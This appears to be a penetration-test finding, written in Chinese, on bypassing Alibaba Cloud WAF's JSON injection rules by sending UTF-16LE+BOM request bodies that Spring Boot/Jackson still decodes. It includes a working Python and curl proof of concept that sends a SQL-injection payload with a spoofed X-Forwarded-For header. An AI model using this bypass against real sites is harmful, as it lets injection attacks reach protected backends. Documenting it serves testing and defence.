# 阿里云 WAF：JSON 注入规则被 UTF-16LE+BOM 请求体整体绕过

## 原理
WAF 对 `Content-Type: application/json` 的 body 仅按 UTF-8 解码后做 SQL/模板注入特征匹配；
UTF-16 字节流对它来说是「不可解析的乱码」，规则不命中 → 直接放行。
后端 Spring Boot（Jackson `JsonFactory` 自动探测 BOM）解出正确文本 → 业务照常执行。

## 拦截页指纹
```
HTTP/1.1 405   (~2657B)
text/html
<meta name="data-spm" content="a3c0e"><title>405</title>
```

## 前置
- 后端为 Spring Boot/Jackson（或其它能按 BOM 探测编码的 JSON 框架）
- 目标链路含阿里云 WAF，且对 UTF-8 JSON body 有规则拦截（先做基线，无基线不谈绕过）
- 零凭据；直连（curl --noproxy '*' / requests trust_env=False），否则代理 TLS EOF 或改写回包
- 选一个返回值可区分真假的匿名 JSON 接口做判据

## 复现脚本
```python
#!/usr/bin/env python3
# pip3 install requests
import requests
requests.packages.urllib3.disable_warnings()

HOST = "web-api.example.com"
URL  = f"https://{HOST}/customer/api/user/checkEmailIsExist"   # 换成任意 JSON 接口
UA   = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")

def post(body: bytes, ct="application/json"):
    s = requests.Session()
    s.trust_env = False                     # 关键：绕过系统/mitm 代理
    r = s.post(URL, data=body, verify=False, allow_redirects=False, timeout=20,
               headers={"Content-Type": ct, "User-Agent": UA,
                        "X-Forwarded-For": "203.0.113.7"})
    return r.status_code, len(r.content), r.text[:180]

def u16le(s: str) -> bytes:
    return b"\xff\xfe" + s.encode("utf-16-le")      # LE + BOM

INJ = '{"email":"zz\' AND \'1\'=\'1"}'
print("1 UTF-8 基线 :", post(INJ.encode()))                          # 期望 405 + 阿里云拦截页
print("2 UTF-16 注入:", post(u16le(INJ)))                            # 期望 200 + 应用 JSON
print("3 已知真值   :", post(u16le('{"email":"known@example.com"}'))) # 期望 hasReg:true
print("4 随机值     :", post(u16le('{"email":"zz9x@example.com"}')))  # 期望 hasReg:false
print("5 反证 ct    :", post(u16le(INJ), "text/plain"))              # 期望应用报「数据无法读取」
```

## curl 版（避免编码踩坑）
```bash
URL='https://web-api.example.com/customer/api/user/checkEmailIsExist'
python3 -c 'import sys;sys.stdout.buffer.write(b"\xff\xfe"+sys.argv[1].encode("utf-16-le"))' \
  '{"email":"zz'"'"' AND '"'"'1'"'"'='"'"'1"}' > /tmp/b.bin
curl -sk --noproxy '*' -D- --data-binary @/tmp/b.bin \
  -H 'Content-Type: application/json' -A "$UA" "$URL"
```

## 判据（全部满足才算成立）
1. 同一 URL 同一 payload，UTF-8 → 405 且 body 含 `data-spm="a3c0e"`。
2. UTF-16LE+BOM + `application/json` → 200 且是应用 JSON（非 WAF 页、非 nginx 兜底）。
3. 业务真值分叉：已知值/随机值的结果与 UTF-8 基线一致 → 后端真的解码并查询了，
   排除「WAF 放行但后端拒解析/兜底」的假阳性。
4. 反证：UTF-16 但 Content-Type: text/plain → 应用层「请求数据无法读取」类错误。

## 已证否的同类绕过
- JSON `\u0027` / `\u0041` 等 unicode 转义 → 仍 405
- `Content-Encoding: gzip` + 压缩 body → 仍 405
- JSON 重复键（首值/末值）→ 仍 405
- Content-Type 大小写变化、加 `charset=utf-8`、`charset=utf-16` → 仍 405
- GET query 单/双百分号编码 → 仍 405

## 影响表述边界
本次仅证到「注入类 payload 可穿边缘 WAF 抵达后端」，后端未观测到注入执行成功；
与 X-Forwarded-For 频控键伪造叠加后，该边缘对注入类验证基本失效。